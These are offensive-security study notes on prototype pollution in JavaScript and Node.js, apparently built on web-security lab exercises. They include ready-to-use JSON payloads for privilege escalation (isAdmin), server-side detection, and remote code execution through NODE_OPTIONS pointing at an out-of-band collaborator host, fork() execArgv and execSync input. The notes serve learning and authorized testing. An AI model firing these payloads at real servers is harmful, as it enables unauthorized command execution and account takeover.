# Prototype Pollution

Prototype pollution vulnerabilities typically arise when a JavaScript function recursively merges an object containing user-controllable properties into an existing object, without first sanitizing the keys:

- Due to the special meaning of `__proto__` in a JavaScript context, the merge operation may assign the nested properties to the object's prototype instead of the target object itself. As a result, the attacker can pollute the prototype with properties containing harmful values, which may subsequently be used by the application in a dangerous way. 
- Common pollution target is `Object.prototype`.

Generic probe with URL source:

- Try polluting `Object.prototype` by injecting an arbitrary property via the query string: `/?__proto__[foo]=bar` and then check in DevConsole if the pollution has been successfull.

If `__proto__` is stripped from any user controllable input, try polluting via the constructor.

- Prototype pollution via the constructor is possible when **the prototype is not set to null** (i.e. Object created with `Object.create(null);`) and the `constructor.prototype` property is user controllable. `constructor.prototype` is equivalent to `__proto__`.

Another possibility is to pollute one of the properties passed to `fetch()` browser API as second parameter. These are passed as an object and therefore, if a suitable source is found, an attacker could pollute `Object.prototype` in order to override one of these properties. Properties could be:

- `headers`
- `body`
- etc.

It's also possible to perform prototype pollution via `Object.defineProperty()`. This method enables the developer to set a non-configurable, non-writable property directly on the affected object. As for `fetch()` API, also `Object.defineProperty()` accepts an object as third parameter. This parameter is called "descriptor" and, being an object, is "pollutable" by the `Object.prototype.

- For example, the descriptor allows to define a default value for the defined property by mean of the `value` descriptor property. If this property is not used, it could be possible for an attacker to override it by prototype pollution.

For server-side prototype pollution, remember that the `for...in` loops also over properties inherited from the prototype. If a user controllable input such as a `POST` request body vulnerable to pollution and its properties are iterated with the `for...in` loop, the injected prototype property will be also evaluated.

- if the polluted property is reflected somewhere, it's easier to identify a server-side pollution.


For example:

```json
{
	"address_line_1":"Wiener HQ",
	"address_line_2":"One Wiener Way",
	"city":"Wienerville",
	"postcode":"BU1 1RP",
	"country":"UK",
	"sessionId":"FP293HMQv1CTO8TZoGSjr5Yu5vDHlsnh",
	"__proto__":{
		"isAdmin":true
	}
}
```

Detecting server-side prototype pollution without polluted property reflection:

- **Status-code override**: for example, in node error responses there's the property `status`. Try overriding this property with values between 400 and 599.
- **JSON spaces override**: The Express framework provides a `json spaces` option, which enables you to configure the number of spaces used to indent any JSON data in the response. Try changing this property. Although the prototype pollution has been fixed in Express 4.17.4, websites that haven't upgraded may still be vulnerable. Remember that Burp auto-indent responses so set the response view to raw.
- **Charset Override**: Try sending a value encoded with a different charset, then override the charset and resend the value to check if the charset on the server has changed. The Express' `body-parser` module uses the property `content-type`. If a suitable prototype pollution source is found, try overriding this property.

Following an example of Charset Override to UTF-7 in Express:

```json
{
    "sessionId":"0123456789",
    "username":"wiener",
    "role":"default",
    "__proto__":{
        "content-type": "application/json; charset=utf-7"
    },
	// OR with constructor.prototype
	"constructor":{
		"prototype":{
			"isAdmin": true
		}
	}
}
```

Example of Node RCE probe:

```json
"__proto__": {
    "shell":"node",
    "NODE_OPTIONS":"--inspect=YOUR-COLLABORATOR-ID.oastify.com\"\".oastify\"\".com"
}
```

If the server uses the `fork()` from `child_process` module: 

- `fork()` accepts an options object in which one of the potential options is the `execArgv` property. If it's left undefined by the developers, this potentially also means it can be controlled via prototype pollution.

Example of Node RCE via `fork()`'s `execArgv` pollution:

```json
"__proto__": {
	"execArgv": [
		"--eval=child_process.execSync('id')"
	]
}
```

If the server code runs `execSync` itself, it could be possible to obtain an RCE by polluting the following properties:

- The `input` property is a string containing the command to execute. If not defined by the developer (the command can be passed also as parameter to the function), it could be polluted.
- The `shell` option lets developers declare a specific shell in which they want the command to run.

Example of RCE via `execSync`:

```json
"__proto__": {
	"shell":"vim",
	"input":":! <command>\n"
}
```

\*Note:

- The `shell` option only accepts the name of the shell's executable and does not allow you to set any additional command-line arguments.
- The shell is always executed with the `-c` argument, which most shells use to let you pass in a command as a string. However, setting the `-c` flag in Node instead runs a syntax check on the provided script, which also prevents it from executing. As a result, although there are workarounds for this, it's generally tricky to use Node itself as a shell for your attack.
- As the `input` property containing your payload is passed via `stdin`, the shell you choose must accept commands from `stdin`.